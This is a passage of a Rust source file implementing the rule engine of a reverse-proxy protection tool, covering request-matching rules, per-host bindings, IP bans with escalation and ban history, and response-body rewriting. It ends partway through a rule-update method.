// SPDX-License-Identifier: GPL-3.0-only
//! Actions engine: rules that watch the requests passing through the core and act on them
//! (block, respond, redirect, ban or just log).
//!
//! Two families in the same model, because in practice they are the same thing:
//!
//! - **By attributes**: evaluated against the request (method, path, query, agent).
//! - **By behaviour**: evaluated on the response status and counted per IP over a sliding window.
//!
//! Where they run depends on what the action needs. Banning and logging are decided after the
//! response, so they read nginx's traffic log and work on every host ([`RuleStore::observe_log`]);
//! blocking, answering, redirecting and rewriting have to cut the request before it reaches the
//! app, so they need the core in the path (`inspect: on`) and never run from the log.
//!
//! The `builtin` rules ship seeded (common exploits, login brute force, the 404 storm of a
//! directory scanner and known scanners). They can be disabled or edited, but not deleted: they
//! are the living documentation of what the engine can do.
//!
//! Live state (counters, bans, recent samples) lives in memory; rules and bans are persisted to
//! JSON next to `hosts.json` so they survive a restart.

use std::borrow::Cow;
use std::collections::{HashMap, VecDeque};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::hosts::{BanStep, Host, ResponseMode};

/// Rule cap: nothing beyond this is checked on the hot path.
pub const MAX_RULES: usize = 200;
/// A rule pack: the library as a file another installation can read.
pub const PACK_FORMAT: &str = "guaita-rules";
pub const PACK_VERSION: u32 = 1;
/// Cap on tracked (rule, IP) keys. 100k ≈ 12 MB, the budget from the report.
pub const MAX_TRACKED: usize = 100_000;
/// Activity samples kept for the panel.
const MAX_HITS: usize = 500;
/// Maximum body buffered for a DOM rewrite by default.
pub const DOM_DEFAULT_BYTES: u64 = 1024 * 1024;
/// Hard ceiling: above this nothing is rewritten, the response is let through (memory rules).
pub const DOM_MAX_BYTES: u64 = 8 * 1024 * 1024;
/// Evidence entries attached to a ban.
const EVIDENCE: usize = 5;
/// A sensible minimum and maximum window; below there is no signal, above it wastes memory.
const MIN_WINDOW_S: u64 = 5;
const MAX_WINDOW_S: u64 = 7 * 24 * 3600;

pub(crate) fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or_default()
}

fn day_index() -> u64 {
    now_ms() / 86_400_000
}

// ---------------------------------------------------------------------------------------------
// Model
// ---------------------------------------------------------------------------------------------

/// What the rule does when it fires.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ActionKind {
    /// `403` with no body: door closed.
    Block,
    /// Custom status and body.
    Status,
    /// Redirect with `Location`.
    Redirect,
    /// Blocklist with TTL (and escalation on repeat offences).
    Ban,
    /// Only counts and leaves evidence in the panel.
    Log,
    /// Rewrites the response body (HTML/text): adds a script, changes a piece of text…
    Dom,
}

impl ActionKind {
    pub fn label(self) -> &'static str {
        match self {
            ActionKind::Block => "Block",
            ActionKind::Status => "Respond",
            ActionKind::Redirect => "Redirect",
            ActionKind::Ban => "Ban",
            ActionKind::Log => "Log",
            ActionKind::Dom => "Rewrite",
        }
    }

    fn can_run_on_response(self) -> bool {
        matches!(self, ActionKind::Ban | ActionKind::Log)
    }

    /// Whether the core has to be in the request path for this action to be possible. Banning
    /// and logging are decided after the response and work from nginx's log alone; blocking,
    /// answering, redirecting and rewriting the body have to cut before (or shape) it, so they
    /// only exist on hosts with `inspect: on`.
    pub fn needs_inspection(self) -> bool {
        !self.can_run_on_response()
    }
}

/// Conditions. A non-empty `status` list turns the rule into a response rule.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Conditions {
    /// Regex on the path (without the query). Empty = any.
    #[serde(default)]
    pub path: String,
    /// Regex on the query string.
    #[serde(default)]
    pub query: String,
    /// Exact method (`POST`); empty = any.
    #[serde(default)]
    pub method: String,
    /// Regex on `User-Agent`.
    #[serde(default)]
    pub agent: String,
    /// Response statuses that count. Non-empty = response rule.
    #[serde(default)]
    pub status: Vec<u16>,
    /// Also count a failed password on the Access list's basic auth (nginx's own 401) on any
    /// path. With path, query and agent empty it matches **only** those failures.
    #[serde(default)]
    pub access_auth: bool,
    /// AS numbers to match (`AS15169` or `15169`, several separated by `|`, `,` or spaces).
    #[serde(default)]
    pub asn: String,
    /// Network class of the client ASN: `hosting` (datacenter) or `other`.
    #[serde(default)]
    pub asn_class: String,
}

impl Conditions {
    pub fn is_response_rule(&self) -> bool {
        !self.status.is_empty()
    }

    pub fn is_empty(&self) -> bool {
        self.path.trim().is_empty()
            && self.query.trim().is_empty()
            && self.method.trim().is_empty()
            && self.agent.trim().is_empty()
            && self.status.is_empty()
            && !self.access_auth
            && self.asn.trim().is_empty()
            && self.asn_class.trim().is_empty()
    }
}

/// Concrete effect.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Action {
    pub kind: ActionKind,
    /// For `status` and `redirect`.
    #[serde(default)]
    pub status: u16,
    /// Response body for `status`.
    #[serde(default)]
    pub body: String,
    /// Redirect target.
    #[serde(default)]
    pub to: String,
    /// Regex on the response body (`dom` only).
    #[serde(default)]
    pub find: String,
    /// Replacement for `find`; accepts `$1`, `$2`… from the groups.
    #[serde(default)]
    pub replace: String,
    /// Body cap for rewriting. 0 = 1 MiB.
    #[serde(default)]
    pub max_bytes: u64,
    /// Base ban duration.
    #[serde(default = "default_ttl")]
    pub ttl_s: u64,
    /// Escalation on repeat offences: 1st ban, 2nd, 3rd… When the list runs out, `ttl_s` is used.
    #[serde(default = "default_escalate")]
    pub escalate: Vec<u64>,
    /// Cap on automatic bans per day for a single offender (0 = no cap).
    #[serde(default = "default_max_per_day")]
    pub max_per_day: u32,
}

fn default_ttl() -> u64 {
    3600
}

fn default_escalate() -> Vec<u64> {
    vec![3600, 21_600, 86_400, 604_800]
}

fn default_max_per_day() -> u32 {
    3
}

impl Action {
    /// Whether the core has to be in the request path for this action to be possible. A ban — of
    /// the address or of the visitor — runs from the traffic log, so it needs no inspection.
    pub fn needs_inspection(&self) -> bool {
        self.kind.needs_inspection()
    }
}

impl Default for Action {
    fn default() -> Self {
        Action {
            kind: ActionKind::Log,
            status: 0,
            body: String::new(),
            to: String::new(),
            find: String::new(),
            replace: String::new(),
            max_bytes: 0,
            ttl_s: default_ttl(),
            escalate: default_escalate(),
            max_per_day: default_max_per_day(),
        }
    }
}

/// A rule as it travels over the API and is persisted.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Rule {
    #[serde(default)]
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Counts and shows what it would have done, without blocking anything.
    #[serde(default)]
    pub dry_run: bool,
    /// Builtin seed. It is not deleted.
    #[serde(default)]
    pub builtin: bool,
    /// Revision of the builtin text. If the file carries an older one, name and description are
    /// refreshed at startup: they are product text, not user data.
    #[serde(default)]
    pub builtin_rev: u32,
    /// Host the rule is limited to. Empty = all.
    #[serde(default)]
    pub host_id: String,
    #[serde(default)]
    pub when: Conditions,
    /// Hit threshold within `window_s` to fire. 0 = on the first one.
    #[serde(default)]
    pub threshold: u32,
    /// Sliding window in seconds.
    #[serde(default)]
    pub window_s: u64,
    #[serde(default)]
    pub action: Action,
    #[serde(default)]
    pub created_at_ms: u64,
}

fn default_true() -> bool {
    true
}

/// Optional fields for `PATCH /api/rules/{id}`: what does not arrive is not touched.
#[derive(Debug, Default, Deserialize)]
pub struct RulePatch {
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub description: Option<String>,
    #[serde(default)]
    pub enabled: Option<bool>,
    #[serde(default)]
    pub dry_run: Option<bool>,
    #[serde(default)]
    pub host_id: Option<String>,
    #[serde(default)]
    pub when: Option<Conditions>,
    #[serde(default)]
    pub threshold: Option<u32>,
    #[serde(default)]
    pub window_s: Option<u64>,
    #[serde(default)]
    pub action: Option<Action>,
}

/// What an import did, entry by entry: the panel shows it as it is instead of a bare "ok".
#[derive(Debug, Default, Serialize)]
pub struct ImportReport {
    pub imported: Vec<Rule>,
    pub updated: Vec<Rule>,
    pub skipped: Vec<ImportSkip>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ImportSkip {
    pub name: String,
    pub reason: String,
}

impl Rule {
    /// Library rule: enabled per host with a `Binding`.
    fn is_global(&self) -> bool {
        self.host_id.trim().is_empty()
    }

    fn is_dom(&self) -> bool {
        self.action.kind == ActionKind::Dom
    }

    /// Response rule (status + ban/log). A DOM rule may carry a status, but only
    /// as a filter for which responses it rewrites.
    fn is_response_rule(&self) -> bool {
        !self.when.status.is_empty() && !self.is_dom()
    }

    /// Rule pinned to a specific host from the API (compatibility); library rules need an
    /// explicit binding.
    fn pinned_to(&self, host_id: &str) -> bool {
        !self.is_global() && self.host_id == host_id
    }
}

/// Enabling a library rule on a host, with parameters for that host only.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Binding {
    #[serde(default)]
    pub rule_id: String,
    /// Switched off here even if the rule is active in the library.
    #[serde(default = "default_true")]
    pub enabled: bool,
    /// Overrides the simulation for this host only.
    #[serde(default)]
    pub dry_run: Option<bool>,
    /// Overrides the action parameters (body, target, find/replace…) without changing the
    /// kind: the library decides what the rule does.
    #[serde(default)]
    pub action: Option<Action>,
}

/// What a host's bindings add up to, so the hosts list can say at a glance how a host is
/// protected without opening it. Counts only rules that are switched on in both places.
#[derive(Debug, Clone, Default, Serialize)]
pub struct HostRuleSummary {
    /// Active bindings (rule enabled in the library and not switched off on the host).
    pub active: usize,
    /// Of those, the ones only measuring.
    pub dry_run: usize,
    /// Of those, the ones that ban (the host's Ban tab decides how).
    pub ban: usize,
    /// Of those, the ones that cannot run without `inspect: on`.
    pub needs_inspection: usize,
}

/// An already compiled DOM rewrite, ready to be applied to a response body.
#[derive(Clone)]
pub struct Rewrite {
    pub rule_id: String,
    pub rule_name: String,
    pub find: regex::bytes::Regex,
    pub replace: String,
    pub max_bytes: usize,
    /// Status filter; empty = any response.
    pub statuses: Vec<u16>,
    pub dry_run: bool,
}

impl Rewrite {
    /// Applies the substitution. The replacement accepts `$1`, `$2`… and is expanded in bytes so
    /// that bodies which are not UTF-8 do not break.
    pub fn apply(&self, body: &[u8]) -> Vec<u8> {
        let template = self.replace.as_bytes();
        self.find
            .replace_all(body, |caps: &regex::bytes::Captures| {
                let mut expanded = Vec::new();
                caps.expand(template, &mut expanded);
                expanded
            })
            .into_owned()
    }
}

/// One request for the simulator: the same fields whether it comes from the core's flows or from
/// a line of nginx's log, which is what lets a rule be tried on hosts without inspection.
#[derive(Debug, Clone, Default)]
pub struct RequestSample {
    pub host_id: String,
    pub method: String,
    /// Path, with the query appended when the source only has one string (the flows).
    pub path: String,
    pub query: String,
    pub client_ip: String,
    pub agent: String,
    /// The visitor id this line carries, already verified: empty when it names nobody.
    pub profile: String,
    pub status: Option<u16>,
    pub at_ms: u64,
}

/// What the data plane needs to rewrite a given response.
pub struct RewritePlan {
    pub rewrites: Vec<Rewrite>,
    pub host_id: String,
    pub client_ip: String,
    pub method: String,
    pub path: String,
}

impl RewritePlan {
    /// Buffer cap: the largest among the rules touching this response.
    pub fn cap(&self) -> usize {
        self.rewrites
            .iter()
            .map(|rewrite| rewrite.max_bytes)
            .max()
            .unwrap_or(DOM_DEFAULT_BYTES as usize)
            .clamp(1024, DOM_MAX_BYTES as usize)
    }
}

/// Data of a rewrite to record the hit in the activity.
pub struct RewriteEvent<'a> {
    pub rule_id: &'a str,
    pub host_id: &'a str,
    pub ip: &'a str,
    pub method: &'a str,
    pub path: &'a str,
    pub status: u16,
    pub simulated: bool,
}

/// Binding of a rule to a specific host, if it exists.
fn binding_for<'a>(
    bindings: &'a HashMap<String, Vec<Binding>>,
    rule_id: &str,
    host_id: &str,
) -> Option<&'a Binding> {
    bindings
        .get(host_id)?
        .iter()
        .find(|binding| binding.rule_id == rule_id)
}

/// Is the rule active on this host? The library alone does nothing: a binding is required.
fn applies(bindings: &HashMap<String, Vec<Binding>>, rule: &Rule, host_id: &str) -> bool {
    if !rule.enabled {
        return false;
    }
    if rule.is_global() {
        binding_for(bindings, &rule.id, host_id).is_some_and(|binding| binding.enabled)
    } else {
        rule.pinned_to(host_id)
    }
}

/// Copy of the rule with the parameters the host overrides.
fn effective(rule: &Rule, binding: Option<&Binding>) -> Rule {
    let mut effective = rule.clone();
    if let Some(binding) = binding {
        if let Some(action) = &binding.action {
            effective.action = action.clone();
        }
        if let Some(dry_run) = binding.dry_run {
            effective.dry_run = dry_run;
        }
    }
    effective
}

/// Counts one host's bindings. Shared by [`RuleStore::host_summary`] and the list-wide pass.
fn summarize(inner: &Inner, bindings: &[Binding]) -> HostRuleSummary {
    let mut summary = HostRuleSummary::default();
    for binding in bindings {
        let Some(compiled) = inner
            .rules
            .iter()
            .find(|compiled| compiled.rule.id == binding.rule_id)
        else {
            continue;
        };
        if !compiled.rule.enabled || !binding.enabled {
            continue;
        }
        let rule = effective(&compiled.rule, Some(binding));
        summary.active += 1;
        if rule.dry_run {
            summary.dry_run += 1;
        }
        if rule.action.kind == ActionKind::Ban {
            summary.ban += 1;
        }
        if rule.action.needs_inspection() {
            summary.needs_inspection += 1;
        }
    }
    summary
}

/// Engine decision for a request.
#[derive(Debug, Clone, PartialEq)]
pub enum Decision {
    /// Follows the normal path.
    Pass,
    /// The core responds without touching the upstream.
    Respond {
        status: u16,
        body: String,
        rule_id: String,
        rule_name: String,
    },
    /// Redirect.
    Redirect {
        status: u16,
        to: String,
        rule_id: String,
        rule_name: String,
    },
}

impl Decision {
    pub fn rule_id(&self) -> Option<&str> {
        match self {
            Decision::Pass => None,
            Decision::Respond { rule_id, .. } | Decision::Redirect { rule_id, .. } => {
                Some(rule_id.as_str())
            }
        }
    }

    pub fn status(&self) -> Option<u16> {
        match self {
            Decision::Pass => None,
            Decision::Respond { status, .. } | Decision::Redirect { status, .. } => Some(*status),
        }
    }
}

/// What the engine needs to know about a request.
#[derive(Debug, Clone, Copy)]
pub struct RequestInfo<'a> {
    pub host_id: &'a str,
    pub method: &'a str,
    pub path: &'a str,
    pub query: &'a str,
    pub client_ip: &'a str,
    pub user_agent: &'a str,
    /// The visitor id from the signed cookie; empty when the request carried none. The strike
    /// count and the window counters follow it when present, so neighbours behind one address do
    /// not share a threshold.
    pub profile: &'a str,
    /// Autonomous system of the client address, when the ASN database resolved it.
    pub asn: Option<u32>,
    /// `hosting` or `other` for that ASN, empty when unknown.
    pub asn_class: &'a str,
}

/// An active ban.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Ban {
    pub ip: String,
    /// Host the block came through. Empty = manual ban (not from a host).
    #[serde(default)]
    pub host_id: String,
    pub rule_id: String,
    pub rule_name: String,
    pub reason: String,
    /// A manual ban cancels and replaces the automatic one.
    #[serde(default)]
    pub manual: bool,
    pub created_at_ms: u64,
    pub until_ms: u64,
    /// How many times this IP has been banned (for escalation).
    pub strikes: u32,
    #[serde(default)]
    pub evidence: Vec<Evidence>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Evidence {
    pub ts_ms: u64,
    pub host_id: String,
    pub ip: String,
    pub method: String,
    pub path: String,
    pub status: Option<u16>,
}

/// Recent sample for the activity tab.
#[derive(Debug, Clone, Serialize)]
pub struct Hit {
    pub ts_ms: u64,
    pub rule_id: String,
    pub rule_name: String,
    pub host_id: String,
    pub ip: String,
    pub method: String,
    pub path: String,
    pub status: Option<u16>,
    pub action: &'static str,
    /// `true` if the rule is in `dry_run`: it was recorded but not applied.
    pub simulated: bool,
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct RuleActivity {
    pub hits: u64,
    pub last_ms: u64,
}

#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize)]
struct Strike {
    count: u32,
    day: u64,
    today: u32,
}

#[derive(Debug, Default, Serialize, Deserialize)]
struct BanFile {
    #[serde(default)]
    bans: Vec<Ban>,
    #[serde(default)]
    strikes: HashMap<String, Strike>,
}

/// How many bans stay in the log, and for how long. A ban that expired yesterday is still the
/// answer to "why did that address stop working?", but the file must not grow without bound.
const BAN_HISTORY: usize = 500;
const BAN_HISTORY_DAYS: u64 = 30;
const BAN_HISTORY_VERSION: u8 = 1;

/// A ban as it happened, kept after it expires. Automatic and manual bans land here; a ban
/// imported from a community list does not (it is the list's decision, and it arrives in
/// thousands).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BanRecord {
    pub ip: String,
    #[serde(default)]
    pub host_id: String,
    #[serde(default)]
    pub rule_id: String,
    pub rule_name: String,
    #[serde(default)]
    pub reason: String,
    #[serde(default)]
    pub manual: bool,
    pub created_at_ms: u64,
    pub until_ms: u64,
    #[serde(default)]
    pub strikes: u32,
}

#[derive(Debug, Default, Serialize, Deserialize)]
struct BanHistoryFile {
    #[serde(default)]
    version: u8,
    #[serde(default)]
    entries: Vec<BanRecord>,
}

// ---------------------------------------------------------------------------------------------
// Store
// ---------------------------------------------------------------------------------------------

#[derive(Default)]
struct Inner {
    rules: Vec<Compiled>,
    /// Key `(rule_id, offender)`, instants of the hits inside the window.
    counters: HashMap<(String, String), VecDeque<Instant>>,
    bans: HashMap<String, Ban>,
    /// Strikes per offender: the visitor id when the request presents one, the address otherwise.
    /// A shared address's neighbours do not share the count.
    strikes: HashMap<String, Strike>,
    /// Addresses and visitors serving a challenge instead of a ban (in memory: it lasts minutes).
    challenges: crate::challenge::Store,
    activity: HashMap<String, RuleActivity>,
    recent: VecDeque<Hit>,
    /// Bans already placed, newest last. Bounded by count and age, written next to `bans.json`.
    history: VecDeque<BanRecord>,
    /// host_id -> active library rules (and their parameters) on that host.
    bindings: HashMap<String, Vec<Binding>>,
    /// host_id -> what a ban means on that host (the three-step ladder) and whether it can
    /// serve a challenge. Kept in sync from `HostStore` at boot and on every host save.
    ban_policies: HashMap<String, HostBanPolicy>,
    /// Compiled regexes of the DOM rules; invalidated when rules or bindings are edited.
    dom_cache: HashMap<(String, String), DomCompiled>,
    /// CIDR ban index: community prefixes and IPv6 /64 bans cover many addresses.
    cidr4: HashMap<(u8, u32), String>,
    cidr6: HashMap<(u8, u128), String>,
    cidr4_bits: Vec<u8>,
    cidr6_bits: Vec<u8>,
}

/// What a ban means on a host: step by strike (challenge or address), plus whether the host can
/// serve the proof-of-work challenge at all. Unknown hosts (tests, deleted hosts) cannot serve a
/// challenge, so every strike bans the address.
#[derive(Debug, Clone)]
pub struct HostBanPolicy {
    pub steps: Vec<BanStep>,
    pub can_challenge: bool,
}

impl Default for HostBanPolicy {
    fn default() -> Self {
        HostBanPolicy {
            steps: crate::hosts::default_ban_steps(),
            can_challenge: false,
        }
    }
}

impl HostBanPolicy {
    /// The step for the Nth offence (1-based). Past the last step the last one repeats.
    fn step(&self, count: u32) -> BanStep {
        if self.steps.is_empty() {
            return BanStep::Ip;
        }
        let index = (count.saturating_sub(1) as usize).min(self.steps.len() - 1);
        self.steps[index]
    }
}

struct DomCompiled {
    regex: regex::bytes::Regex,
}

struct Compiled {
    rule: Rule,
    path: Option<Regex>,
    query: Option<Regex>,
    agent: Option<Regex>,
}

pub struct RuleStore {
    rules_path: PathBuf,
    bans_path: PathBuf,
    /// `/data/ban-history.json`: the bans that already happened, expired or not.
    history_path: PathBuf,
    /// Off when the operator turned the on-disk history off: nothing is written and the file
    /// is removed. The bans themselves are live state and keep being persisted either way.
    persist_history: AtomicBool,
    inner: Mutex<Inner>,
}

impl RuleStore {
    /// Loads rules and bans. If there is no rules file, it seeds the builtin ones.
    pub fn load(rules_path: &Path, bans_path: &Path) -> RuleStore {
        let (loaded, bindings) = read_rules_file(rules_path);
        let seeded = loaded.is_empty();
        // The builtins this file already knew: anything else it is about to receive is new here.
        let known: Vec<String> = loaded
            .iter()
            .filter(|rule| rule.builtin && rule.is_global())
            .map(|rule| rule.id.clone())
            .collect();
        let mut rules = if seeded { builtin_rules() } else { loaded };
        // A new version may bring example rules the file does not have yet.
        let mut added: Vec<String> = Vec::new();
        for builtin in builtin_rules() {
            if !rules.iter().any(|rule| rule.id == builtin.id) {
                if builtin.builtin && builtin.is_global() {
                    added.push(builtin.id.clone());
                }
                rules.push(builtin);
            }
        }
        // Name and description of builtin rules are product text: if the file carries an old
        // revision, the text is refreshed. Conditions are only repaired when the stored copy still
        // carries the previous factory ones: then nobody edited them.
        let mut refreshed = false;
        for builtin in builtin_rules() {
            let Some(stored) = rules
                .iter_mut()
                .find(|rule| rule.id == builtin.id && rule.builtin)
            else {
                continue;
            };
            if previous_conditions(&builtin.id).contains(&stored.when) {
                stored.when = builtin.when.clone();
                refreshed = true;
            }
            if stored.builtin_rev < builtin.builtin_rev {
                stored.name = builtin.name;
                stored.description = builtin.description;
                stored.builtin_rev = builtin.builtin_rev;
                refreshed = true;
            }
        }
        let mut inner = Inner {
            rules: compile_all(&rules),
            bindings,
            ..Inner::default()
        };
        if let Ok(raw) = std::fs::read_to_string(bans_path)
            && let Ok(file) = serde_json::from_str::<BanFile>(&raw)
        {
            inner.bans = file
                .bans
                .into_iter()
                .filter(|ban| ban.until_ms > now_ms())
                .map(|ban| (ban.ip.clone(), ban))
                .collect();
            inner.strikes = file.strikes;
        }
        // The retired ban-by-cookie store: a clean removal, and an upgrade leaves no stale file
        // claiming visitors are still blocked.
        let _ = std::fs::remove_file(bans_path.with_file_name("profiles.json"));
        rebuild_ban_index(&mut inner);
        let history_path = bans_path.with_file_name("ban-history.json");
        if let Ok(raw) = std::fs::read_to_string(&history_path)
            && let Ok(file) = serde_json::from_str::<BanHistoryFile>(&raw)
            && file.version == BAN_HISTORY_VERSION
        {
            let cutoff = now_ms().saturating_sub(BAN_HISTORY_DAYS * 86_400_000);
            inner.history = file
                .entries
                .into_iter()
                .filter(|record| record.created_at_ms >= cutoff)
                .collect();
        }
        // A host that still carries the whole builtin set never curated it: the rules that arrive
        // in this version are bound there too, or an existing installation would never see them.
        // A host with a hand-picked list is left alone; the panel offers the new rule in its
        // Actions tab.
        let adopted = !seeded && adopt_new_builtins(&mut inner, &known, &added);
        let store = RuleStore {
            rules_path: rules_path.to_path_buf(),
            bans_path: bans_path.to_path_buf(),
            history_path,
            persist_history: AtomicBool::new(true),
            inner: Mutex::new(inner),
        };
        if seeded || refreshed || adopted || !rules_path.exists() {
            store.persist_rules();
        }
        store
    }

    pub fn list(&self) -> Vec<Rule> {
        self.inner
            .lock()
            .unwrap()
            .rules
            .iter()
            .map(|compiled| compiled.rule.clone())
            .collect()
    }

    pub fn get(&self, id: &str) -> Option<Rule> {
        self.inner
            .lock()
            .unwrap()
            .rules
            .iter()
            .find(|compiled| compiled.rule.id == id)
            .map(|compiled| compiled.rule.clone())
    }

    /// A host without bindings is a new or migrated host: it adopts the builtin rules so the
    /// factory protection is not lost. A host with an empty list was configured by hand already.
    pub fn ensure_host(&self, host_id: &str) {
        if host_id.trim().is_empty() {
            return;
        }
        let mut inner = self.inner.lock().unwrap();
        if inner.bindings.contains_key(host_id) {
            return;
        }
        let bindings: Vec<Binding> = inner
            .rules
            .iter()
            .filter(|compiled| compiled.rule.builtin && compiled.rule.is_global())
            .map(|compiled| Binding {
                rule_id: compiled.rule.id.clone(),
                enabled: true,
                dry_run: None,
                action: None,
            })
            .collect();
        inner.bindings.insert(host_id.to_string(), bindings);
        self.persist_rules_locked(&inner);
    }

    /// Seeds the bindings and the ban ladder of every host at startup (migrating installations).
    pub fn sync_hosts(&self, hosts: &[Host]) {
        for host in hosts {
            self.ensure_host(&host.id);
            self.set_host_ban_policy(host);
        }
    }

    /// Remembers what a ban does on this host. The render only emits the challenge location for
    /// proxy hosts that are not gRPC, so anything else treats a challenge step as an IP ban.
    pub fn set_host_ban_policy(&self, host: &Host) {
        let can_challenge = host.response == ResponseMode::Proxy && !host.grpc;
        self.set_ban_policy(&host.id, host.ban_steps.clone(), can_challenge);
    }

    /// Sets the three-step ladder for a host directly (also the tests' entry point).
    pub fn set_ban_policy(&self, host_id: &str, mut steps: Vec<BanStep>, can_challenge: bool) {
        crate::hosts::normalize_ban_steps(&mut steps);
        self.inner.lock().unwrap().ban_policies.insert(
            host_id.to_string(),
            HostBanPolicy {
                steps,
                can_challenge,
            },
        );
    }

    /// Active bindings of a host, already filtered to rules that exist.
    pub fn host_bindings(&self, host_id: &str) -> Vec<Binding> {
        let inner = self.inner.lock().unwrap();
        inner
            .bindings
            .get(host_id)
            .map(|list| {
                list.iter()
                    .filter(|binding| {
                        inner
                            .rules
                            .iter()
                            .any(|compiled| compiled.rule.id == binding.rule_id)
                    })
                    .cloned()
                    .collect()
            })
            .unwrap_or_default()
    }

    /// Counts a host's active bindings for the hosts list: what protects it, without opening it.
    /// A binding counts only when the rule is enabled in the library and it is not switched off
    /// on the host; `dry_run` and the action come from the host's override when it has one.
    pub fn host_summary(&self, host_id: &str) -> HostRuleSummary {
        let inner = self.inner.lock().unwrap();
        inner
            .bindings
            .get(host_id)
            .map(|bindings| summarize(&inner, bindings))
            .unwrap_or_default()
    }

    /// The same for every host at once: the list asks for all of them on every refresh, and one
    /// lock is cheaper than one per row when an installation has hundreds of hosts.
    pub fn summaries(&self) -> HashMap<String, HostRuleSummary> {
        let inner = self.inner.lock().unwrap();
        inner
            .bindings
            .iter()
            .map(|(host_id, bindings)| (host_id.clone(), summarize(&inner, bindings)))
            .collect()
    }

    /// Enables or reconfigures a rule on a host. The action kind cannot be changed:
    /// that is done in the library.
    pub fn upsert_binding(&self, host_id: &str, binding: Binding) -> Result<Binding, String> {
        if host_id.trim().is_empty() {
            return Err("invalid host".to_string());
        }
        let mut inner = self.inner.lock().unwrap();
        let rule = inner
            .rules
            .iter()
            .find(|compiled| compiled.rule.id == binding.rule_id)
            .map(|compiled| compiled.rule.clone())
            .ok_or_else(|| "rule not found".to_string())?;
        if let Some(action) = &binding.action
            && action.kind != rule.action.kind
        {
            return Err("per-host configuration cannot change the action kind".to_string());
        }
        validate(&effective(&rule, Some(&binding)))?;
        {
            let list = inner.bindings.entry(host_id.to_string()).or_default();
            match list.iter_mut().find(|slot| slot.rule_id == binding.rule_id) {
                Some(slot) => *slot = binding.clone(),
                None => list.push(binding.clone()),
            }
        }
        inner.dom_cache.clear();
        self.persist_rules_locked(&inner);
        Ok(binding)
    }

    /// Forgets the bindings of a deleted host.
    pub fn forget_host(&self, host_id: &str) {
        let mut inner = self.inner.lock().unwrap();
        let dropped_policy = inner.ban_policies.remove(host_id).is_some();
        if inner.bindings.remove(host_id).is_some() || dropped_policy {
            inner.dom_cache.clear();
            self.persist_rules_locked(&inner);
        }
    }

    /// Removes the rule from a host. Returns `false` if it was not there.
    pub fn remove_binding(&self, host_id: &str, rule_id: &str) -> bool {
        let mut inner = self.inner.lock().unwrap();
        let removed = inner
            .bindings
            .get_mut(host_id)
            .map(|list| {
                let before = list.len();
                list.retain(|binding| binding.rule_id != rule_id);
                list.len() != before
            })
            .unwrap_or(false);
        if removed {
            inner.dom_cache.clear();
            self.persist_rules_locked(&inner);
        }
        removed
    }

    /// DOM rules touching this request, compiled against the catalogue and the bindings.
    pub fn rewrites(&self, req: &RequestInfo<'_>) -> Vec<Rewrite> {
        let mut inner = self.inner.lock().unwrap();
        let indexes: Vec<usize> = inner
            .rules
            .iter()
            .enumerate()
            .filter(|(_, compiled)| {
                let rule = &compiled.rule;
                applies(&inner.bindings, rule, req.host_id) && rule.is_dom()
            })
            .map(|(index, _)| index)
            .collect();

        let mut out = Vec::new();
        for index in indexes {
            if !matches_request(&inner.rules[index], req, false) {
                continue;
            }
            let binding =
                binding_for(&inner.bindings, &inner.rules[index].rule.id, req.host_id).cloned();
            let rule = effective(&inner.rules[index].rule, binding.as_ref());
            let find = rule.action.find.trim().to_string();
            if find.is_empty() {
                continue;
            }
            let key = (rule.id.clone(), find.clone());
            if !inner.dom_cache.contains_key(&key) {
                match regex::bytes::Regex::new(&find) {
                    Ok(regex) => {
                        inner.dom_cache.insert(key.clone(), DomCompiled { regex });
                    }
                    // A rule that arrived corrupt does not take the hot path down.
                    Err(_) => continue,
                }
            }
            let Some(compiled) = inner.dom_cache.get(&key) else {
                continue;
            };
            out.push(Rewrite {
                rule_id: rule.id.clone(),
                rule_name: rule.name.clone(),
                find: compiled.regex.clone(),
                replace: rule.action.replace.clone(),
                max_bytes: dom_cap(&rule.action),
                statuses: rule.when.status.clone(),
                dry_run: rule.dry_run,
            });
        }
        out
    }

    /// Records an applied (or simulated) rewrite in the activity.
    pub fn note_rewrite(&self, event: &RewriteEvent<'_>) {
        let mut inner = self.inner.lock().unwrap();
        let Some(rule) = inner
            .rules
            .iter()
            .find(|compiled| compiled.rule.id == event.rule_id)
            .map(|compiled| compiled.rule.clone())
        else {
            return;
        };
        let req = RequestInfo {
            host_id: event.host_id,
            method: event.method,
            path: event.path,
            query: "",
            client_ip: event.ip,
            user_agent: "",
            profile: "",
            asn: None,
            asn_class: "",
        };
        record_hit(&mut inner, &rule, &req, Some(event.status), event.simulated);
    }

    /// Creates a rule. The id is derived from the name if none is given.
    pub fn create(&self, mut rule: Rule) -> Result<Rule, String> {
        let mut inner = self.inner.lock().unwrap();
        if inner.rules.len() >= MAX_RULES {
            return Err(format!("maximum of {MAX_RULES} rules"));
        }
        rule.builtin = false;
        rule.builtin_rev = 0;
        rule.id = unique_id(&inner, &rule.id, &rule.name)?;
        rule.created_at_ms = now_ms();
        validate(&rule)?;
        inner.rules.push(Compiled::try_new(rule.clone())?);
        inner.dom_cache.clear();
        self.persist_rules_locked(&inner);
        Ok(rule)
    }

    /// Updates only what arrives.
    pub fn update(&self, id: &str, patch: RulePatch) -> Result<Rule, String> {
        let mut inner = self.inner.lock().unwrap();
        let index = inner
            .rules
            .iter()
